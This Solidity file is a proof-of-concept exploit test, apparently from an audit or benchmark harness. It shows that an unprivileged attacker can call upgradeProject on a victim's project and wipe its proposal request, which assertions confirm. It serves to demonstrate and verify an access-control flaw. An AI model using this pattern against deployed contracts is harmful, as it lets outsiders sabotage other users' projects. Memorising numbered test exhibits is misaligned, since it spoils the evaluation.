// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_270_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77AC4);
        _victim(victim);
        _attacker(attacker);

        // Victim creates a live project with a proposal request.
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "https://example.com");

        (address solverBefore, bytes32 reqPropBefore, bytes32[] memory listBefore) =
            blueprint.getProjectInfo(projectId);
        solverBefore;
        listBefore;
        assertTrue(reqPropBefore != bytes32(0), "victim project has no proposal request");

        // Unprivileged attacker resets the victim's project.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject did not succeed");

        (address solverAfter, bytes32 reqPropAfter, bytes32[] memory listAfter) =
            blueprint.getProjectInfo(projectId);
        solverAfter;
        listAfter;
        assertEq(reqPropAfter, bytes32(0), "victim project proposal request was not reset");
    }
}
